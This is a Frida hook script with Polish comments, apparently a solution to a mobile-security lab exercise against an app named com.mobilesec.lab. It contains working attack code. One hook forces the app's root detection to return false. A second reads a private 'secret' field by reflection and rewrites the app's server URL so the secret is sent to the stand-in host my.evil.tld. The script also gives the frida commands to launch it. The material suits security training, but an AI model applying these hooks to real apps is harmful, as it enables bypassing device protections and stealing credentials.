/*
 * BAISM CW-4 — Polaczony skrypt obu bypassow
 * ------------------------------------------------------------
 *   Hook #1 : com.mobilesec.lab.RootDetector.isDeviceRooted()           TRUE  -> FALSE
 *   Hook #2 : com.mobilesec.lab.Networking.prepareUrlToSendDataToSecureServer()
 *             securecopanyserver.pl -> my.evil.tld  (sekret czytany refleksja)
 *
 * Uruchomienie (spawn):
 *   frida -U -f com.mobilesec.lab -l bypass.js
 * Uruchomienie (attach do dzialajacej aplikacji):
 *   frida -U -l bypass.js MobileSecLab
 */

Java.perform(function () {

    /* ---------- Hook #1: obejscie detekcji roota ---------- */
    var RootDetector = Java.use("com.mobilesec.lab.RootDetector");
    RootDetector.isDeviceRooted.implementation = function () {
        console.log("[Hook#1] isDeviceRooted() -> wymuszam FALSE (oryginalnie TRUE)");
        return false;
    };
    console.log("[Hook#1] Hook detekcji roota zainstalowany.");

    /* ---------- Hook #2: podmiana URL + refleksja ---------- */
    var Networking = Java.use("com.mobilesec.lab.Networking");
    var EVIL_BASE  = "https://my.evil.tld/v1/auth?";

    Networking.prepareUrlToSendDataToSecureServer.implementation = function () {
        var secret;
        try {
            var field = this.getClass().getDeclaredField("secret"); // refleksja
            field.setAccessible(true);
            secret = field.get(this);
        } catch (e) {
            secret = this.secret.value; // skrocony idiom Fridy (tez refleksja)
        }

        var evilUrl = EVIL_BASE + secret;
        console.log("[Hook#2] Przechwycony sekret : " + secret);
        console.log("[Hook#2] Podmieniony URL     : " + evilUrl);
        return evilUrl;
    };
    console.log("[Hook#2] Hook podmiany URL zainstalowany.");
});
